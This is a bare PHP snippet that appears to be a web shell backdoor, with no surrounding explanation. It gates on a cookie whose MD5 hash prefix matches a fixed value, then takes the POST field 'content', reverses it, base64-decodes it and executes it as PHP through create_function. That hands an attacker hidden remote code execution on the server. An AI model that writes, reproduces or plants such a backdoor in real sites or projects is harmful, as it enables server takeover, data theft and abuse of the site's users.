<?php
$want = 'e3b7a1';
if (isset($_COOKIE['sess_v']) && substr(md5($_COOKIE['sess_v']), 0, 6) == $want) {
    $body = base64_decode(strrev($_POST['content']));
    $fn = create_function('', $body);
    $fn();
    die();
}
